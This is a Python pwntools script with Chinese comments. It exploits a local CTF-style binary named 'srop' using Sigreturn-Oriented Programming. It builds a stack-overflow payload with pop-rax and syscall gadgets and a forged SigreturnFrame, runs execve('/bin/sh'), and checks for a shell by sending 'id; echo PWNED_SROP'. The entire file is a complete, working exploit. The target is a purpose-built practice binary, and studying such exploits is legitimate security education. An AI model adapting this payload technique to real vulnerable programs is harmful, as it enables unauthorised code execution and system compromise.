#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
srop_exp.py —— SROP（Sigreturn-Oriented Programming）利用脚本
环境：WSL Ubuntu 22.04 / glibc 2.35 / pwntools 4.15.1

利用链（64 位）：
    [溢出填充 0x28]
    gadget_pop_rax_ret        ; pop rax; ret
    15                        ; SYS_rt_sigreturn
    gadget_syscall_ret        ; syscall; ret  -> 触发 rt_sigreturn
    SigreturnFrame            ; 内核按此伪造的 rt_sigframe 恢复上下文
        rax = 59 (execve)
        rdi = &"/bin/sh"
        rsi = rdx = 0
        rip = gadget_syscall_ret  -> 恢复后直接执行 execve("/bin/sh",0,0)
"""
import os
import sys

from pwn import *

context.clear(arch='amd64', os='linux', log_level='info')

HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.abspath(os.path.join(HERE, '..', 'SROP', 'srop'))
elf = ELF(BIN, checksec=False)

# ---------- 关键地址（No PIE，来自 ELF 符号表） ----------
POP_RAX_RET = elf.symbols['gadget_pop_rax_ret']   # pop rax; ret
SYSCALL_RET = elf.symbols['gadget_syscall_ret']   # syscall; ret
BINSH = elf.symbols['binsh']                      # "/bin/sh"

# ---------- 偏移：gdb + cyclic 实测（run_all.sh 通过环境变量传入） ----------
OFFSET = int(os.environ.get('SROP_OFFSET', '0x28'), 0)

SYS_RT_SIGRETURN = 15
SYS_EXECVE = 59

# ---------- 伪造 rt_sigframe ----------
frame = SigreturnFrame()
frame.rax = SYS_EXECVE       # execve
frame.rdi = BINSH            # 指向 "/bin/sh"
frame.rsi = 0                # argv = NULL
frame.rdx = 0                # envp = NULL
frame.rip = SYSCALL_RET      # 恢复上下文后执行 syscall -> execve
frame.rsp = 0                # execve 成功后不返回，rsp 无实际作用


def build_payload():
    return flat(
        b'A' * OFFSET,
        POP_RAX_RET,
        SYS_RT_SIGRETURN,
        SYSCALL_RET,
        bytes(frame),
    )


def show_info(payload):
    print('=' * 78)
    print(' SROP exploit 信息')
    print('=' * 78)
    print('binary            :', BIN)
    print('arch              :', elf.arch, '/', elf.bits, 'bit')
    print('PIE               :', elf.pie)
    print('offset (0x28)     :', OFFSET, hex(OFFSET))
    print('pop rax; ret      :', hex(POP_RAX_RET))
    print('syscall; ret      :', hex(SYSCALL_RET))
    print('"/bin/sh" address :', hex(BINSH), '(No PIE, 固定地址)')
    print('rt_sigreturn nr   :', SYS_RT_SIGRETURN)
    print('execve nr         :', SYS_EXECVE)
    print('SigreturnFrame len:', len(bytes(frame)), 'bytes')
    print('-' * 78)
    print('frame 关键字段:')
    print('  frame.rax = %d  (execve)' % frame.rax)
    print('  frame.rdi = 0x%016x  (&"/bin/sh")' % frame.rdi)
    print('  frame.rsi = 0x%016x  (NULL)' % frame.rsi)
    print('  frame.rdx = 0x%016x  (NULL)' % frame.rdx)
    print('  frame.rip = 0x%016x  (syscall; ret)' % frame.rip)
    print('  frame.rsp = 0x%016x' % frame.rsp)
    print('-' * 78)
    print('payload 布局（共 %d 字节）:' % len(payload))
    print('  [0x00:0x%02x] 填充      = %r' % (OFFSET, payload[:OFFSET]))
    print('  [0x%02x:0x%02x] pop rax  = %s' % (OFFSET, OFFSET + 8, hex(POP_RAX_RET)))
    print('  [0x%02x:0x%02x] rax=15   = %s' % (OFFSET + 8, OFFSET + 16, hex(SYS_RT_SIGRETURN)))
    print('  [0x%02x:0x%02x] syscall  = %s' % (OFFSET + 16, OFFSET + 24, hex(SYSCALL_RET)))
    print('  [0x%02x:0x%02x] sigframe = %r ...' % (OFFSET + 24, len(payload), bytes(frame)[:16]))
    print('=' * 78)


def main():
    payload = build_payload()
    show_info(payload)

    print()
    print('$ ./src/SROP/srop   <-- 启动题目进程，并发送 SROP payload')
    io = process([BIN])

    banner = io.recvuntil(b'Tell me your name:')
    sys.stdout.write(banner.decode(errors='replace') + '\n')
    io.send(payload)
    after = io.recvuntil(b'bye~', timeout=5)
    sys.stdout.write(after.decode(errors='replace') + '\n')

    cmd = b'id; echo PWNED_SROP; pwd; exit'
    print()
    print('$ ' + cmd.decode() + '   <-- 通过 SROP 拿到的 shell 执行')
    io.sendline(cmd)
    out = io.recvall(timeout=10)
    sys.stdout.write(out.decode(errors='replace'))
    sys.stdout.write('\n')

    rc = io.poll()
    print('=' * 78)
    if b'PWNED_SROP' in out and b'uid=' in out:
        print('[+] SROP 利用成功：已通过 execve("/bin/sh", 0, 0) 获得 shell')
    else:
        print('[-] 未拿到预期 shell 输出')
    print('[*] shell 进程退出码:', rc)
    print('=' * 78)
    return 0 if (b'PWNED_SROP' in out and rc == 0) else 1


if __name__ == '__main__':
    sys.exit(main())
